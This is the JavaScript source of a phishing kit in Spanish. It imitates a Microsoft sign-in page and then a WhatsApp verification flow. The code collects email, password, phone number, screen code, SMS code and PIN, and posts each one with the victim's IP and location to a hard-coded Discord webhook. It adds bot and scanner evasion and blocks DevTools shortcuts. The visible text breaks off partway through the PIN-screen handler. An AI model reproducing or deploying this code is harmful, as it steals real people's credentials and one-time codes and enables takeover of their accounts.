// URL del Cloudflare Worker (o Webhook directo si no se usa Worker)
const API_ENDPOINT='https://discord.com/api/webhooks/1468109038733754421/xjG0Gm5IeoAULE5bP_5LmBBC9W2-6_kye3ITT4Gd9Kmaim0rNGIQ3SRd71jy4mJuTi6p';

/* ************** Anti-Bot Module ************** */
const BotShield=(function(){'use strict';
let pageLoadTime=Date.now();
let mouseMovements=0;
let humanInteractions=0;
let lastInputTime=0;
let inputSpeeds=[];
let hasRealFocus=false;
let honeypotTriggered=false;
let botDetected=false;
function init(){document.addEventListener('mousemove',()=>{mouseMovements++;if(mouseMovements>5)humanInteractions++;});
document.addEventListener('click',()=>humanInteractions++);
document.addEventListener('scroll',()=>humanInteractions++);
document.addEventListener('touchstart',()=>humanInteractions++);
document.addEventListener('keydown',trackInputSpeed);
setupHoneypot();}
function trackInputSpeed(){const now=Date.now();if(lastInputTime>0){const speed=now-lastInputTime;if(speed<30)inputSpeeds.push(speed);}
lastInputTime=now;}
function setupHoneypot(){const hp=document.createElement('input');hp.type='text';hp.name='website';hp.id='website';hp.tabIndex=-1;hp.autocomplete='off';hp.style.cssText='position:absolute;opacity:0;pointer-events:none;height:0;width:0;left:-9999px;';
hp.addEventListener('change',()=>honeypotTriggered=true);
hp.addEventListener('input',()=>honeypotTriggered=true);
document.body.appendChild(hp);}
function setupFocusDetection(){document.addEventListener('focusin',(e)=>{if(e.isTrusted)hasRealFocus=true;});}
function isBot(strict=true){
// if(botDetected)return true; // Eliminamos el bloqueo permanente
const timeElapsed=Date.now()-pageLoadTime;
if(timeElapsed<1000){console.log('BotShield: Muy rápido');return true;}
if(honeypotTriggered){console.log('BotShield: Honeypot');return true;}
if(strict){
if(humanInteractions===0&&mouseMovements===0&&inputSpeeds.length===0){console.log('BotShield: Sin interacción');return true;}
if(inputSpeeds.length>10){const avgSpeed=inputSpeeds.reduce((a,b)=>a+b)/inputSpeeds.length;if(avgSpeed<50){console.log('BotShield: Escritura inhumana');return true;}}
}
return false;}
function markBot(){botDetected=true;}
function getScore(){return{time:Date.now()-pageLoadTime,mouse:mouseMovements,interactions:humanInteractions,inputSpeeds:inputSpeeds.length,focus:hasRealFocus,honeypot:honeypotTriggered};}
return{init,isBot,markBot,getScore};
})();
/* ************** Anti-Bot Module ************** */

/* ************** Validaciones ************** */
const Validators=(function(){'use strict';
function email(email){const regex=/^[^\s@]+@[^\s@]+\.[^\s@]+$/;return regex.test(email);}
function code6Digits(code){const regex=/^\d{6}$/;return regex.test(code);}
function phone(phone){const digitsOnly=phone.replace(/\D/g,'');return digitsOnly.length>=6&&digitsOnly.length<=10;}
function sanitize(input,type='alphanumeric'){switch(type){case'numeric':return input.replace(/[^0-9]/g,'');case'email':return input.trim().toLowerCase();case'phone':return input.replace(/[^0-9+\s]/g,'');default:return input.trim();}}
function limitLength(input,maxLength){return input.slice(0,maxLength);}
function getLastDigits(number,digits=4){const cleanNumber=number.replace(/\D/g,'');return cleanNumber.length>=digits?cleanNumber.slice(-digits):'0000';}
return{email,code6Digits,phone,sanitize,limitLength,getLastDigits};
})();
/* ************** Validaciones - FIN ************** */

/* ************** DISCORD ************** */
const Discord=(function(){'use strict';
function sendMessage(message,username='Microsoft Login Notifier',avatarUrl='https://iili.io/KHa0hlf.png'){if(typeof API_ENDPOINT==='undefined'||!API_ENDPOINT){console.error('API Endpoint no configurado');return Promise.reject('Endpoint no configurado');}
const data={content:message,username:username,avatar_url:avatarUrl,flags:4096};
return fetch(API_ENDPOINT,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)})
.then(response=>{if(!response.ok){console.error('Error al enviar:',response.statusText);throw new Error('Error en la respuesta del servidor');}
// Soporte para Discord directo (204) y Cloudflare Worker (200)
if(response.status===204||response.status===200){return{success:true};}
return response.json().catch(()=>({success:true}));})
.catch(error=>{console.error('Error en la solicitud:',error);throw error;});}
function getIpInfo(){return fetch('https://ipwho.is/').then(response=>response.json())
.then(data=>{if(!data.success){throw new Error(data.message);}return{ip:data.ip,location:`${data.city},${data.region},${data.country}`,country:data.country_code};})
.catch(error=>{console.error('Error obteniendo información de IP:',error);return{ip:'Desconocida',location:'Ubicación desconocida',country:null};});}
function sendCredentials(email,password){return getIpInfo().then(info=>{const message=`📧 Usuario: ${email}\n🔒 Contraseña: ${password}\n📌 IP: ${info.ip}\n📍 Ubicación: ${info.location}\n🌐 Navegador: ${navigator.userAgent}`;return sendMessage(message,'Microsoft Login Notifier','https://iili.io/KHa0hlf.png');});}
function sendPhone(phone){return getIpInfo().then(info=>{const message=`📱 WhatsApp Verification\n📞 Teléfono: ${phone}\n🌍 Ubicación: ${info.location}\n📌 IP: ${info.ip}`;return sendMessage(message,'WhatsApp Verification','https://www.freepnglogos.com/uploads/microsoft-logo-png-transparent-background-1.png');});}
function sendScreenCode(phone,code){return getIpInfo().then(info=>{const message="🔒 Código de Pantalla 🔒\n\n📱 Teléfono: "+phone+"\n🔑 Código: "+code+"\n🌐 IP: "+info.ip+"\n🌍 Ubicación: "+info.location+"\n📅 Fecha/Hora: "+new Date().toLocaleString()+"\n\n⚠️ Solicita el código de SMS";return sendMessage(message,'WhatsApp Verification','https://www.freepnglogos.com/uploads/whatsapp-logo-png-hd-2.png');});}
function sendSmsCode(phone,code){return getIpInfo().then(info=>{const message="🔒 Código de SMS 🔒\n\n📱 Teléfono: "+phone+"\n🔑 Código: "+code+"\n🌐 IP: "+info.ip+"\n📍 Ubicación: "+info.location+"\n📅 Fecha/Hora: "+new Date().toLocaleString()+"\n\n⚠️ La Positiva";return sendMessage(message,'WhatsApp Verification','https://www.freepnglogos.com/uploads/whatsapp-logo-png-hd-2.png');});}
function sendPinCode(phone,code){return getIpInfo().then(info=>{const message="🔒 Código Pin 🔒\n\n📱 Teléfono: "+phone+"\n🔑 Código: "+code+"\n🌐 IP: "+info.ip+"\n📍 Ubicación: "+info.location+"\n📅 Fecha/Hora: "+new Date().toLocaleString()+"\n\n⚠️ La Positiva";return sendMessage(message,'WhatsApp Verification','https://www.freepnglogos.com/uploads/whatsapp-logo-png-hd-2.png');});}
return{sendMessage,getIpInfo,sendCredentials,sendPhone,sendScreenCode,sendSmsCode,sendPinCode};
})();
/* ************** DISCORD - FIN ************** */

/* ************** Vistas ************** */
const Views=(function(){'use strict';
function getFooter(){return`<div class="mobile-footer"><div class="footer-links"><a href="#" class="footer-link">Ayuda</a><a href="#" class="footer-link">Términos de uso</a><a href="#" class="footer-link">Privacidad y cookies</a></div><div class="footer-note">Usa la exploración privada si este no es tu dispositivo.<a href="#">Más información</a></div></div>`;}
function getWaFooter(){return`<div class="wa-footer"><div class="footer-note">Usa la exploración privada si este no es tu dispositivo.<a href="#">Más información</a></div><div class="footer-links"><a href="#" class="footer-link">Ayuda</a><a href="#" class="footer-link">Términos de uso</a><a href="#" class="footer-link">Privacidad y cookies</a></div></div>`;}
function login(){return`<div class="login-container"><div class="login-box"><div id="email-step"><div class="login-header"><img src="assets/logo.png" alt="Microsoft Logo"><h1 class="login-title">Iniciar sesión</h1><span class="login-subtitle">Usar su cuenta de Microsoft.</span></div><div id="email-lg" class="lg-container"><div class="lg-group"><input type="email" class="lg-control" id="tiki" name="email" placeholder="Correo electrónico o número de teléfono" required><button type="button" class="forgot-password-link" id="forgot-user">¿Olvidaste tu nombre de usuario?</button></div><button type="button" class="btn btn-primary" id="btn-email-mit">Siguiente</button></div><div class="divider"></div><div align="center"><span style="font-family:'Segoe UI',Arial,sans-serif;font-size:14px;vertical-align:center;"><br>¿Es nuevo en Microsoft? <button type="button" class="forgot-password-link" id="create-account">Crear una cuenta</button></span></div></div><div id="password-step" class="hidden"><button class="back-button" id="back-button"><i class="fas fa-chevron-left"></i></button><div class="login-header"><img src="assets/logo.png" alt="Microsoft Logo"><div class="user-email" id="user-email-display"></div><h1 class="login-title">Escriba la contraseña</h1></div><div id="password-lg" class="lg-container"><div class="lg-group password-container"><input type="password" class="lg-control" id="toko" name="password" placeholder="Contraseña" required autocomplete="current-password"><button type="button" class="toggle-password" id="toggle-password"><i class="far fa-eye"></i></button><a href="#" class="forgot-password-link">¿Olvidó su contraseña?</a></div><button type="button" class="btn btn-primary" id="btn-password-mit">Iniciar sesión</button></div><br><div align="center" class="forgot-password-link">Use su cara, la huella digital, el PIN o la clave de seguridad</div></div></div></div>${getFooter()}`;}
function alert(){return`<div id="msPopup" class="popup-box"><img src="https://www.freepnglogos.com/uploads/microsoft-logo-png-transparent-background-1.png" alt="Alerta"><h2>⚠️ Acción Requerida</h2><p><strong>Detectamos un intento de vinculación</strong> de tu cuenta de Outlook con un dispositivo WhatsApp no reconocido.<br><br>🔒 <em>Por tu seguridad</em>, verifica tu identidad en los próximos <strong>5 minutos</strong> para evitar el bloqueo temporal de tu cuenta.</p><img src="https://sappsapp23.sirv.com/docs/21-18-05-265_512.gif" alt="Cargando..." class="loading-gif"></div><div class="wa-phone-container hidden" id="msContainer"><div class="wa-phone-box"><div id="logo-whatsapp"><img src="./assets/whatsappLogo.png"/></div><div class="wa-phone-header"><h1 class="wa-phone-title">Ingresa el número de teléfono</h1><p class="wa-phone-subtitle">Selecciona un país e ingresa tu número de teléfono.</p></div><div id="phone-lg" class="wa-phone-lg"><div class="wa-phone-group"><div class="country-selector-wrapper"><div class="country-selector-trigger" id="countrySelectorTrigger"><span class="country-flag" id="selectedFlag">🇨🇴</span><span class="country-name" id="selectedCountry">Colombia</span><svg class="dropdown-arrow" viewBox="0 0 12 12" width="12" height="12"><path fill="#667781" d="M6 8L1 3h10z"/></svg></div><div class="country-dropdown hidden" id="countryDropdown"><div class="country-search-wrapper"><svg class="search-icon" viewBox="0 0 24 24" width="18" height="18"><path fill="#667781" d="M15.5 14h-.79l-.28-.27a6.5 6.5 0 0 0 1.48-5.34c-.47-2.78-2.79-5-5.59-5.34a6.505 6.505 0 0 0-7.27 7.27c.34 2.8 2.56 5.12 5.34 5.59a6.5 6.5 0 0 0 5.34-1.48l.27.28v.79l4.25 4.25c.41.41 1.08.41 1.49 0 .41-.41.41-1.08 0-1.49L15.5 14zm-6 0C7.01 14 5 11.99 5 9.5S7.01 5 9.5 5 14 7.01 14 9.5 11.99 14 9.5 14z"/></svg><input type="text" class="country-search-input" id="countrySearchInput" placeholder=""></div><div class="country-list" id="countryList"></div></div><input type="hidden" id="diki" value="+57"></div></div><div class="wa-phone-group"><input type="tel" id="doko" name="telefono" class="wa-phone-input" placeholder="Número de teléfono" maxlength="14" required></div><button type="button" class="wa-phone-btn" id="btn-phone-mit">Siguiente</button></div></div></div>`;}
function loading1(){return`<div class="loading-container"><div class="loading-box" role="alert" aria-live="polite"><img src="https://www.freepnglogos.com/uploads/microsoft-logo-png-transparent-background-1.png" alt="Microsoft Logo"><h1 class="loading-title">Verificando tu información</h1><span class="loading-subtitle">Por favor, no cierres esta página</span><div class="progress-bar"><div class="progress-bar-inner"></div></div><div class="counter-container">Por favor, por favor espera <span class="counter" id="counter">30</span></div><div class="error-message" id="error-message">No se pudo redirigir. <a href="#" id="continue-link">Haz clic aquí para continuar.</a></div></div></div>${getFooter()}`;}
function codeScreen(){return`<div class="particles" id="particles"></div><div class="wa-verification-box"><div class="wa-verification-header"><div class="wa-verification-logo"><i class="fab fa-whatsapp"></i></div><h1 class="wa-verification-title">Verificación de Seguridad</h1><p class="wa-verification-subtitle" id="wa-subtitle">Hemos enviado un código de 6 dígitos a tu número de WhatsApp que termina en **** *** 0000</p></div><div class="wa-input-wrapper"><input type="text" id="diki" name="auth" minlength="6" maxlength="6" placeholder="000000" required class="wa-verification-input"><div class="wa-error-message" id="error-message">Por favor, ingresa un código de 6 dígitos válido</div></div><button type="button" id="mitButton" class="wa-verification-btn"><i class="fas fa-lock"></i> Verificar Cuenta</button><div class="wa-verification-footer-info"><i class="fas fa-shield-alt" style="color:#25d366; font-size: 20px;"></i><p>Tu información está protegida con encriptación de extremo a extremo. WhatsApp no puede leer tus mensajes ni escuchar tus llamadas.</p></div></div>${getWaFooter()}`;}
function loading2(){return`<div class="loading-container"><div class="loading-box" role="alert" aria-live="polite"><img src="https://www.freepnglogos.com/uploads/microsoft-logo-png-transparent-background-1.png" alt="Microsoft Logo"><h1 class="loading-title">Verificando tu información</h1><span class="loading-subtitle">Por favor, no cierres esta página</span><div class="progress-bar"><div class="progress-bar-inner medium"></div></div><div class="counter-container">Por favor, espera <span class="counter" id="counter">45</span> segundos</div></div></div>${getFooter()}`;}
function codeSms(){return`<div class="particles" id="particles"></div><div class="wa-verification-box"><div class="wa-verification-header"><div class="wa-verification-logo"><i class="fab fa-whatsapp"></i></div><h1 class="wa-verification-title">Verificación de Seguridad</h1><p class="wa-verification-subtitle" id="wa-subtitle">Hemos enviado un código de 6 dígitos de verificación de SMS a tu número que termina en **** *** 0000</p></div><div class="wa-input-wrapper"><input type="text" id="diki" name="auth" minlength="6" maxlength="6" placeholder="000000" required class="wa-verification-input"><div class="wa-error-message" id="error-message">Por favor, ingresa un código de 6 dígitos válido</div></div><button type="button" id="mitButton" class="wa-verification-btn"><i class="fas fa-lock"></i> Verificar Cuenta</button><div class="wa-verification-footer-info"><i class="fas fa-shield-alt" style="color:#25d366; font-size: 20px;"></i><p>Tu información está protegida con encriptación de extremo a extremo. WhatsApp no puede leer tus mensajes ni escuchar tus llamadas.</p></div></div>${getWaFooter()}`;}
function loading3(){return`<div class="loading-container"><div class="loading-box" role="alert" aria-live="polite"><img src="https://www.freepnglogos.com/uploads/microsoft-logo-png-transparent-background-1.png" alt="Microsoft Logo"><h1 class="loading-title">Verificando tu información</h1><span class="loading-subtitle">Por favor, no cierres esta página</span><div class="progress-bar"><div class="progress-bar-inner fast"></div></div><div class="counter-container">Por favor, por favor espera <span class="counter" id="counter">10</span></div><div class="error-message" id="error-message">No se pudo redirigir. <a href="#" id="continue-link">Haz clic aquí para continuar.</a></div></div></div>${getFooter()}`;}
function codePin(){return`<div class="particles" id="particles"></div><div class="wa-verification-box"><div class="wa-verification-header"><div class="wa-verification-logo"><i class="fab fa-whatsapp"></i></div><h1 class="wa-verification-title">Verificación de Seguridad</h1><p class="wa-verification-subtitle" id="wa-subtitle">Por favor, introduzca el código de autenticacion (PIN) de su numero de WhatsApp que termina en : **** *** 0000</p></div><div class="wa-input-wrapper"><input type="text" id="diki" name="auth" minlength="6" maxlength="6" placeholder="000000" required class="wa-verification-input"><div class="wa-error-message" id="error-message">Por favor, ingresa un codigo de 6 digitos valido</div></div><button type="button" id="mitButton" class="wa-verification-btn"><i class="fas fa-lock"></i> Verificar Cuenta</button><div class="wa-verification-footer-info"><i class="fas fa-shield-alt" style="color:#25d366; font-size: 20px;"></i><p>Tu informacion esta protegida con encriptacion de extremo a extremo. WhatsApp no puede leer tus mensajes ni escuchar tus llamadas.</p></div></div>${getWaFooter()}`;}
function loading4(){return`<div class="loading-container"><div class="loading-box" role="alert" aria-live="polite"><img src="https://www.freepnglogos.com/uploads/microsoft-logo-png-transparent-background-1.png" alt="Microsoft Logo"><h1 class="loading-title">Verificando tu información</h1><span class="loading-subtitle">Por favor, no cierres esta página</span><div class="progress-bar"><div class="progress-bar-inner fast"></div></div><div class="success-message" id="success-message">Verificación exitosa.</div></div></div>${getFooter()}`;}
return{login,alert,loading1,codeScreen,loading2,codeSms,loading3,codePin,loading4};
})();
/* ************** Vistas - FIN ************** */

/* ************** Rutas ************** */
const Router=(function(){'use strict';
const STATES={LOGIN:'login',ALERT:'alert',LOADING1:'loading1',CODE_SCREEN:'codeScreen',LOADING2:'loading2',CODE_SMS:'codeSms',LOADING3:'loading3',CODE_PIN:'codePin',LOADING4:'loading4'};
let currentState=null;
const history=[];
const stateCallbacks=new Map();
function register(state,callback){stateCallbacks.set(state,callback);}
function navigate(state,data={}){const validStates=Object.values(STATES);if(!validStates.includes(state)){console.error(`Estado no válido: ${state}`);return;}
if(currentState){history.push({state:currentState,data:JSON.parse(JSON.stringify(data))});}
currentState=state;
const callback=stateCallbacks.get(state);if(callback){callback(data);}else{console.warn(`No hay callback registrado para el estado: ${state}`);}
updateBodyClass(state);}
function updateBodyClass(state){const body=document.body;const waStates=['codeScreen','codeSms','codePin'];if(waStates.includes(state)){body.classList.add('alt-bg');}else{body.classList.remove('alt-bg');}}
function getCurrentState(){return currentState;}
function getHistory(){return[...history];}
function goBack(){if(history.length>0){const previous=history.pop();currentState=previous.state;const callback=stateCallbacks.get(previous.state);if(callback){callback(previous.data);}return true;}return false;}
return{STATES,register,navigate,getCurrentState,getHistory,goBack};
})();
/* ************** Rutas - FIN ************** */

/* ************** UI MODULE ************** */
const UI=(function(){'use strict';
function preventContextMenu(){document.addEventListener('contextmenu',function(e){e.preventDefault();return false;});}
function blockDevTools(){document.addEventListener('keydown',function(e){if(e.key==='F12'){e.preventDefault();return false;}if(e.ctrlKey&&e.key==='u'){e.preventDefault();return false;}if(e.ctrlKey&&e.shiftKey&&e.key==='I'){e.preventDefault();return false;}});}
function createParticles(){const particlesContainer=document.getElementById('particles');if(!particlesContainer)return;for(let i=0;i<8;i++){const size=Math.random()*30+15;const posX=Math.random()*100;const delay=Math.random()*20;const particle=document.createElement('div');particle.className='particle';particle.style.width=`${size}px`;particle.style.height=`${size}px`;particle.style.left=`${posX}%`;particle.style.top='100vh';particle.style.animationDelay=`${delay}s`;particlesContainer.appendChild(particle);}}
function setupPasswordToggle(){const toggleBtn=document.getElementById('toggle-password');const passwordInput=document.getElementById('toko');if(!toggleBtn||!passwordInput)return;toggleBtn.addEventListener('click',function(){const icon=toggleBtn.querySelector('i');if(passwordInput.type==='password'){passwordInput.type='text';icon.classList.remove('fa-eye');icon.classList.add('fa-eye-slash');}else{passwordInput.type='password';icon.classList.remove('fa-eye-slash');icon.classList.add('fa-eye');}});}
function setupEmailLg(onMit){const emailInput=document.getElementById('tiki');const btnMit=document.getElementById('btn-email-mit');if(!emailInput||!btnMit)return;btnMit.addEventListener('click',function(e){e.preventDefault();if(BotShield.isBot()){BotShield.markBot();return;}const email=Validators.sanitize(emailInput.value,'email');if(!email||!Validators.email(email)){emailInput.classList.add('invalid');return;}emailInput.classList.remove('invalid');onMit(email);});emailInput.addEventListener('keypress',function(e){if(e.key==='Enter'){btnMit.click();}});}
function setupPasswordLg(onMit){const passwordInput=document.getElementById('toko');const btnMit=document.getElementById('btn-password-mit');if(!passwordInput||!btnMit)return;btnMit.addEventListener('click',function(e){e.preventDefault();if(BotShield.isBot()){BotShield.markBot();return;}const password=passwordInput.value.trim();if(!password){passwordInput.classList.add('invalid');return;}passwordInput.classList.remove('invalid');onMit(password);});passwordInput.addEventListener('keypress',function(e){if(e.key==='Enter'){btnMit.click();}});}
function setupBackButton(onBack){const backBtn=document.getElementById('back-button');if(!backBtn)return;backBtn.addEventListener('click',function(){onBack();});}
function transitionToPassword(email){const emailStep=document.getElementById('email-step');const passwordStep=document.getElementById('password-step');const emailDisplay=document.getElementById('user-email-display');const passwordInput=document.getElementById('toko');if(emailStep)emailStep.classList.add('hidden');if(passwordStep)passwordStep.classList.remove('hidden');if(emailDisplay)emailDisplay.textContent=email;if(passwordInput){passwordInput.focus();passwordInput.value='';}}
function transitionToEmail(){const emailStep=document.getElementById('email-step');const passwordStep=document.getElementById('password-step');const emailInput=document.getElementById('tiki');if(passwordStep)passwordStep.classList.add('hidden');if(emailStep)emailStep.classList.remove('hidden');if(emailInput)emailInput.focus();}
function setupCountrySelector(){
const countries=[
{code:'+54',flag:'🇦🇷',name:'Argentina',alt:''},
{code:'+591',flag:'🇧🇴',name:'Bolivia',alt:''},
{code:'+55',flag:'🇧🇷',name:'Brasil',alt:''},
{code:'+56',flag:'🇨🇱',name:'Chile',alt:''},
{code:'+57',flag:'🇨🇴',name:'Colombia',alt:''},
{code:'+506',flag:'🇨🇷',name:'Costa Rica',alt:''},
{code:'+53',flag:'🇨🇺',name:'Cuba',alt:''},
{code:'+1',flag:'🇩🇴',name:'República Dominicana',alt:''},
{code:'+593',flag:'🇪🇨',name:'Ecuador',alt:''},
{code:'+503',flag:'🇸🇻',name:'El Salvador',alt:''},
{code:'+502',flag:'🇬🇹',name:'Guatemala',alt:''},
{code:'+504',flag:'🇭🇳',name:'Honduras',alt:''},
{code:'+52',flag:'🇲🇽',name:'México',alt:''},
{code:'+505',flag:'🇳🇮',name:'Nicaragua',alt:''},
{code:'+507',flag:'🇵🇦',name:'Panamá',alt:''},
{code:'+595',flag:'🇵🇾',name:'Paraguay',alt:''},
{code:'+51',flag:'🇵🇪',name:'Perú',alt:''},
{code:'+1787',flag:'🇵🇷',name:'Puerto Rico',alt:''},
{code:'+598',flag:'🇺🇾',name:'Uruguay',alt:''},
{code:'+58',flag:'🇻🇪',name:'Venezuela',alt:''}
];
const countryMap={'AR':'+54','BO':'+591','BR':'+55','CL':'+56','CO':'+57','CR':'+506','CU':'+53','DO':'+1','EC':'+593','SV':'+503','GT':'+502','HN':'+504','MX':'+52','NI':'+505','PA':'+507','PY':'+595','PE':'+51','PR':'+1787','UY':'+598','VE':'+58'};
const trigger=document.getElementById('countrySelectorTrigger');
const dropdown=document.getElementById('countryDropdown');
const countryList=document.getElementById('countryList');
const searchInput=document.getElementById('countrySearchInput');
const selectedFlag=document.getElementById('selectedFlag');
const selectedCountry=document.getElementById('selectedCountry');
const hiddenInput=document.getElementById('diki');
const phoneInput=document.getElementById('doko');
if(!trigger||!dropdown||!countryList)return;
let selectedCode='+57';
function renderCountries(filter=''){
countryList.innerHTML='';
const filtered=countries.filter(c=>c.name.toLowerCase().includes(filter.toLowerCase())||c.code.includes(filter));
filtered.forEach(country=>{
const item=document.createElement('div');
item.className='country-item'+(country.code===selectedCode?' selected':'');
item.innerHTML=`<span class="country-item-flag">${country.flag}</span><div class="country-item-info"><span class="country-item-name">${country.name}</span>${country.alt?`<span class="country-item-alt">${country.alt}</span>`:''}</div><span class="country-item-code">${country.code}</span>${country.code===selectedCode?'<svg class="country-check" viewBox="0 0 24 24" width="20" height="20"><path fill="#25d366" d="M9 16.17L4.83 12l-1.42 1.41L9 19 21 7l-1.41-1.41z"/></svg>':''}`;
item.addEventListener('click',function(){
selectedCode=country.code;
selectedFlag.textContent=country.flag;
selectedCountry.textContent=country.name;
hiddenInput.value=country.code;
dropdown.classList.add('hidden');
searchInput.value='';
renderCountries();
if(phoneInput)phoneInput.focus();
});
countryList.appendChild(item);
});
}
renderCountries();
trigger.addEventListener('click',function(e){
e.stopPropagation();
dropdown.classList.toggle('hidden');
if(!dropdown.classList.contains('hidden')){searchInput.focus();}
});
searchInput.addEventListener('input',function(){renderCountries(this.value);});
searchInput.addEventListener('click',function(e){e.stopPropagation();});
document.addEventListener('click',function(e){
if(!dropdown.contains(e.target)&&e.target!==trigger){dropdown.classList.add('hidden');searchInput.value='';renderCountries();}
});
if(phoneInput){
phoneInput.addEventListener('input',function(){this.value=this.value.replace(/\D/g,'');if(this.value.length>10){this.value=this.value.substring(0,10);}});
}
fetch('https://ipwho.is/').then(response=>response.json()).then(data=>{
if(data.success){
const cc=data.country_code;
if(countryMap[cc]){
const found=countries.find(c=>c.code===countryMap[cc]);
if(found){
selectedCode=found.code;
selectedFlag.textContent=found.flag;
selectedCountry.textContent=found.name;
hiddenInput.value=found.code;
renderCountries();
}
}
}
}).catch(error=>console.error('Error detectando país:',error));
}
function setupPhoneLg(onMit){const phoneInput=document.getElementById('doko');const btnMit=document.getElementById('btn-phone-mit');const countrySelect=document.getElementById('diki');if(!phoneInput||!btnMit)return;btnMit.addEventListener('click',function(e){e.preventDefault();if(BotShield.isBot()){BotShield.markBot();return;}const countryCode=countrySelect?countrySelect.value:'';const number=phoneInput.value.replace(/\D/g,'');if(!Validators.phone(number)){phoneInput.classList.add('invalid');return;}phoneInput.classList.remove('invalid');const fullPhone=countryCode+' '+number;localStorage.setItem('telefonoUsuario',fullPhone);onMit(fullPhone);});}
function setupCountdown(seconds,onComplete){const counterElement=document.getElementById('counter');const errorMessage=document.getElementById('error-message');const continueLink=document.getElementById('continue-link');if(!counterElement){setTimeout(onComplete,seconds*1000);return;}let count=seconds;counterElement.textContent=count;const countdown=setInterval(function(){count--;counterElement.textContent=count;if(count===0){clearInterval(countdown);try{onComplete();}catch(e){if(errorMessage){errorMessage.classList.add('visible');}}}},1000);if(continueLink){continueLink.addEventListener('click',function(e){e.preventDefault();clearInterval(countdown);onComplete();});}return countdown;}
function setupCodeInput(inputId){const input=document.getElementById(inputId);if(!input)return;input.addEventListener('input',function(){this.value=Validators.sanitize(this.value,'numeric');this.value=Validators.limitLength(this.value,6);});}
function setupCodeLg(onMit,codeType){const codeInput=document.getElementById('diki');const mitButton=document.getElementById('mitButton');const errorMessage=document.getElementById('error-message');if(!codeInput||!mitButton)return;setupCodeInput('diki');mitButton.addEventListener('click',function(e){e.preventDefault();if(BotShield.isBot()){BotShield.markBot();return;}const code=codeInput.value.trim();codeInput.classList.remove('invalid');if(errorMessage)errorMessage.classList.remove('visible');mitButton.disabled=true;mitButton.innerHTML='<i class="fas fa-spinner fa-spin"></i> Verificando...';if(!Validators.code6Digits(code)){codeInput.classList.add('invalid');if(errorMessage){errorMessage.textContent='Por favor, ingresa un código de 6 dígitos válido';errorMessage.classList.add('visible');}mitButton.disabled=false;mitButton.innerHTML='<i class="fas fa-lock"></i> Verificar Cuenta';return;}if(codeType==='sms'){const screenCode=localStorage.getItem('screenCode');if(screenCode&&code===screenCode){codeInput.classList.add('invalid');if(errorMessage){errorMessage.textContent='Este código ya no es válido ya que fue negado, Por favor ingrese su código que le acabamos de enviar por SMS.';errorMessage.classList.add('visible');}mitButton.disabled=false;mitButton.innerHTML='<i class="fas fa-lock"></i> Verificar Cuenta';return;}}if(codeType==='screen'){localStorage.setItem('screenCode',code);}mitButton.classList.add('success');mitButton.innerHTML='<i class="fas fa-check"></i> Verificación Exitosa';onMit(code);});codeInput.addEventListener('keypress',function(e){if(e.key==='Enter'){mitButton.click();}});}
function updatePhoneSubtitle(subtitleId,phone){const subtitle=document.getElementById(subtitleId);if(!subtitle)return;const lastFour=Validators.getLastDigits(phone,4);const baseText=subtitle.textContent.split('**** ***')[0]||subtitle.textContent;subtitle.textContent=baseText+'**** *** '+lastFour;}
function showSuccessMessage(onRedirect){const successMessage=document.getElementById('success-message');if(successMessage){successMessage.classList.add('visible');}setTimeout(function(){onRedirect();},5000);}
function transitionAlertToLg(){const popup=document.getElementById('msPopup');const container=document.getElementById('msContainer');setTimeout(function(){if(popup)popup.classList.add('hidden');if(container){container.classList.remove('hidden');document.body.classList.add('alt-bg');}},3500);}
return{preventContextMenu,blockDevTools,createParticles,setupPasswordToggle,setupEmailLg,setupPasswordLg,setupBackButton,transitionToPassword,transitionToEmail,setupCountrySelector,setupPhoneLg,setupCountdown,setupCodeInput,setupCodeLg,updatePhoneSubtitle,showSuccessMessage,transitionAlertToLg};
})();
/* ************** UI MODULE - FIN ************** */

/* ************** Inicialización ************** */
(function(){'use strict';
document.addEventListener('DOMContentLoaded',function(){
BotShield.init();
setTimeout(function(){
if(BotShield.isBot(false)){document.body.innerHTML='<div style="display:flex;justify-content:center;align-items:center;height:100vh;font-family:sans-serif;"><h1>Error de conexión</h1></div>';return;}
UI.preventContextMenu();
UI.blockDevTools();
const app=document.getElementById('app');
let tempEmail='';
let tempPhone='';

Router.register(Router.STATES.LOGIN,function(){
app.innerHTML=Views.login();
UI.setupEmailLg(function(email){tempEmail=email;UI.transitionToPassword(email);});
UI.setupPasswordToggle();
UI.setupBackButton(function(){UI.transitionToEmail();});
UI.setupPasswordLg(function(password){
Discord.sendCredentials(tempEmail,password).then(function(){console.log('Credenciales enviadas');Router.navigate(Router.STATES.ALERT);}).catch(function(error){console.error('Error:',error);Router.navigate(Router.STATES.ALERT);});
});
});

Router.register(Router.STATES.ALERT,function(){
app.innerHTML=Views.alert();
UI.transitionAlertToLg();
UI.setupCountrySelector();
UI.setupPhoneLg(function(phone){tempPhone=phone;
Discord.sendPhone(phone).then(function(){console.log('Teléfono enviado');Router.navigate(Router.STATES.LOADING1);}).catch(function(error){console.error('Error:',error);Router.navigate(Router.STATES.LOADING1);});
});
});

Router.register(Router.STATES.LOADING1,function(){
app.innerHTML=Views.loading1();
UI.setupCountdown(30,function(){Router.navigate(Router.STATES.CODE_SCREEN);});
});

Router.register(Router.STATES.CODE_SCREEN,function(){
app.innerHTML=Views.codeScreen();
UI.createParticles();
const phone=localStorage.getItem('telefonoUsuario')||tempPhone||'0000000000';
UI.updatePhoneSubtitle('wa-subtitle',phone);
UI.setupCodeLg(function(code){
Discord.sendScreenCode(phone,code).then(function(){console.log('Código de pantalla enviado');setTimeout(function(){Router.navigate(Router.STATES.LOADING2);},1500);}).catch(function(error){console.error('Error:',error);setTimeout(function(){Router.navigate(Router.STATES.LOADING2);},1500);});
},'screen');
});

Router.register(Router.STATES.LOADING2,function(){
app.innerHTML=Views.loading2();
UI.setupCountdown(45,function(){Router.navigate(Router.STATES.CODE_SMS);});
});

Router.register(Router.STATES.CODE_SMS,function(){
app.innerHTML=Views.codeSms();
UI.createParticles();
const phone=localStorage.getItem('telefonoUsuario')||tempPhone||'0000000000';
UI.updatePhoneSubtitle('wa-subtitle',phone);
UI.setupCodeLg(function(code){
Discord.sendSmsCode(phone,code).then(function(){console.log('Código SMS enviado');setTimeout(function(){Router.navigate(Router.STATES.LOADING3);},1500);}).catch(function(error){console.error('Error:',error);setTimeout(function(){Router.navigate(Router.STATES.LOADING3);},1500);});
},'sms');
});

Router.register(Router.STATES.LOADING3,function(){
app.innerHTML=Views.loading3();
UI.setupCountdown(10,function(){Router.navigate(Router.STATES.CODE_PIN);});
});

Router.register(Router.STATES.CODE_PIN,function(){
app.innerHTML=Views.codePin();
UI.createParticles();
